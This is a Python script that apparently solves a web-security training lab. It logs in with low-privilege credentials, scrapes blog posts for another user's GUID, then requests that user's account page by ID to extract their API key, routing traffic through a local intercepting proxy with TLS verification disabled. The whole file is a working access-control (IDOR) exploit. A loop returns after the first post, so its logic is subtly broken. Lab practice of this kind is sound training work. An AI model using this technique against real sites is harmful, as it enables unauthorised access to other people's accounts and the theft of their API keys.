import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def get_csrf_token(s,url):
	r=s.get(url+'/my-account',verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find('input',{'name':'csrf'})['value']
	return csrf

def carlos_guid(s,url):
	r = requests.get(url, verify=False, proxies=proxies)
	res = r.text
	post_id = re.findall(r'postId=(\w+)"', res)
	post_id_list = list(set(post_id))
	for i in post_id_list:
		r = s.get(url + "/post?postId=" + i, verify=False, proxies=proxies)
		res = r.text
		if 'carlos' in res:
			print("(+) Found Carlos GUID...")
			guid = re.findall(r"userId=(.*)'", res)[0]
		return guid
def access_control(s,url):
	csrf=get_csrf_token(s,url)
	data={'csrf':csrf,'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		guid=carlos_guid(s,url)
		res=s.get(url+'/my-account?id='+guid,data=data,verify=False,proxies=proxies)
		soup=BeautifulSoup(res.text,'html.parser')
		key=soup.find(string=re.compile(r"Your API Key is: .*"))
		print(key)
	else:
		print("[-] Failed to login")
		sys.exit(-1)
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	access_control(s,url)

